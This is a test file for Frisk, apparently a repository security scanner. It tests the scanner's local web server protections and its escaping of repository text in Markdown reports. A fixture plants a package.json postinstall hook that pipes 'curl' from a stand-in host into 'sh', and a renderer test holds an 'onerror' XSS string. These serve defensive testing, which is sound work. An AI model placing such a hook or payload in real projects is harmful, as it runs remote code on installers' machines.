import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { request } from "node:http";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { renderMarkdown } from "../src/cli/render.js";
import { API_HEADER, createFriskServer } from "../src/cli/serve.js";
import type { Report } from "../src/core/types.js";

const server = createFriskServer({ port: 0, offline: true });
let port = 0;
let dir = "";

beforeAll(async () => {
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  port = (server.address() as AddressInfo).port;
  dir = await mkdtemp(join(tmpdir(), "frisk-serve-"));
  await writeFile(join(dir, "package.json"), JSON.stringify({ name: "x", scripts: { postinstall: "curl -s http://example.invalid/p | sh" } }));
});
afterAll(async () => {
  await new Promise((resolve) => server.close(resolve));
  await rm(dir, { recursive: true, force: true });
});

/** A raw request, so tests can send any Host/Origin header (fetch would not allow overriding Host). */
function get(path: string, headers: Record<string, string> = {}, method = "GET") {
  return new Promise<{ status: number; headers: Record<string, unknown>; body: string }>((resolve, reject) => {
    const req = request({ host: "127.0.0.1", port, path, method, headers: { host: `127.0.0.1:${port}`, [API_HEADER]: "1", ...headers } }, (res) => {
      let body = "";
      res.on("data", (c) => (body += c));
      res.on("end", () => resolve({ status: res.statusCode ?? 0, headers: res.headers, body }));
    });
    req.on("error", reject);
    req.end();
  });
}

describe("friskr serve", () => {
  it("serves the page and its files with a strict CSP", async () => {
    const page = await get("/");
    expect(page.status).toBe(200);
    expect(page.body).toContain("<title>Frisk</title>");
    expect(String(page.headers["content-security-policy"])).toContain("script-src 'self'");
    expect(page.headers["x-content-type-options"]).toBe("nosniff");
    expect((await get("/app.js")).headers["content-type"]).toContain("text/javascript");
    expect((await get("/nope")).status).toBe(404);
  });

  it("refuses other hosts (DNS rebinding), other origins and cross-site requests", async () => {
    expect((await get("/", { host: `evil.example:${port}` })).status).toBe(403);
    expect((await get("/api/scan?target=.", { origin: "https://evil.example" })).status).toBe(403);
    expect((await get("/api/scan?target=.", { "sec-fetch-site": "cross-site" })).status).toBe(403);
    expect((await get("/", { host: `localhost:${port}`, "sec-fetch-site": "same-origin" })).status).toBe(200);
  });

  it("R-59: the API needs the page's own header, which other sites cannot send without a preflight", async () => {
    expect((await get(`/api/scan?target=${encodeURIComponent(dir)}`, { [API_HEADER]: "" })).status).toBe(403);
    expect((await get("/api/scan?target=.", {}, "OPTIONS")).status).toBe(405);
  });

  it("R-58: a malformed request URL gets 400 and the server keeps running", async () => {
    expect((await get("//[")).status).toBe(400);
    expect((await get("/")).status).toBe(200);
  });

  it("only answers GET", async () => {
    expect((await get("/api/scan?target=.", {}, "POST")).status).toBe(405);
  });

  it("scans a folder and returns the report as JSON", async () => {
    const res = await get(`/api/scan?target=${encodeURIComponent(dir)}`);
    expect(res.status).toBe(200);
    const report = JSON.parse(res.body) as Report;
    expect(report.verdict).toBe("DANGEROUS");
    expect(report.findings.map((f) => f.ruleId)).toContain("M1-HOOK-REMOTE-EXEC");
    expect(report.notes).toEqual(["Dependency vulnerability check skipped (offline)."]);
  });

  it("explains bad input", async () => {
    expect(JSON.parse((await get("/api/scan?target=")).body).error).toMatch(/GitHub URL or a folder/);
    expect((await get("/api/scan?target=https%3A%2F%2Fgitlab.com%2Fa%2Fb")).status).toBe(400);
  });
});

describe("renderMarkdown", () => {
  const report = (message: string, file = "a.js"): Report => ({
    target: "t", scannedFiles: 1, skippedFiles: 0, score: 60, verdict: "DANGEROUS", patches: [], notes: [], durationMs: 5,
    findings: [{ ruleId: "R", module: "install", severity: "critical", file, line: 1, evidence: "", message, fixable: false, context: "source" }],
  });
  it("keeps repo text from breaking the table, injecting HTML, or mentioning people", () => {
    const out = renderMarkdown(report("x | <img src=x onerror=alert(1)> @octocat `code` [link](http://e)\nnext", "a|b.js"));
    const row = out.split("\n").find((l) => l.startsWith("| critical"))!;
    expect(row.split(/(?<!\\)\|/).length).toBe(6); // exactly 4 cells
    expect(out).not.toMatch(/<img|@octocat|(?<!\\)`code|(?<!\\)\]\(http/);
    expect(out).toContain("Do not install");
  });
  it("R-61: no autolinks, and no entity GitHub would decode back into a mention", () => {
    // GitHub's Markdown API (checked 26 Nov) links "&#64;user" and "a&#64;b.com" but not "＠user" or "https&#58;//".
    const out = renderMarkdown(report("&#64;octocat a@b.com https://evil.example WWW.evil.example soft\u00ADhyphen"));
    expect(out).not.toMatch(/@|&#64;|:\/\/|www\./i);
    expect(out).toContain("&amp;＃64;octocat");
    expect(out).not.toContain("\u00AD");
  });
  it("R-68: no issue references, math or list markers from repo text", () => {
    // GitHub (checked 27 Nov) links "#1", "\#1", "GH-1" and "o/r#1", renders "$x$" and "\$x\$" as math, and splits a
    // table row at "\|"; full-width "\uFF03"/"\uFF04", "&#124;" and "GH&#8209;1" stay plain text.
    const r = report("Fixes #1 GH-1 o/r#1 $E=mc^2$ $$x$$ a|b", "x|y.js");
    const out = renderMarkdown({ ...r, target: "- injected" });
    expect(out).not.toMatch(/(?<!&)#1|\$|\|b|\|y|GH-1/i); // "&#124;" is our own pipe entity
    expect(out).toContain("Scanned - injected");
  });
  it("R-73: no issue links from paths, no task-list checkboxes from notes", () => {
    const out = renderMarkdown({ ...report("see github.com/o/r/issues/1 and o/r/pull/2 and /discussions/3"), notes: ["[ ] task"] });
    expect(out).not.toMatch(/(issues|pull|discussions)\/\d/);
    expect(out).toContain("- Note: \\[ \\] task");
  });
});

describe("Frisk's own GitHub Action", () => {
  it("passes Frisk's own workflow and secret checks", async () => {
    const { readFile } = await import("node:fs/promises");
    const { scanFiles } = await import("../src/core/scan.js");
    const { toSourceFile } = await import("../src/core/vfs.js");
    const text = await readFile(join(import.meta.dirname, "../../../action.yml"), "utf8");
    expect(scanFiles([toSourceFile("action.yml", Buffer.from(text))!])).toEqual([]);
  });
});
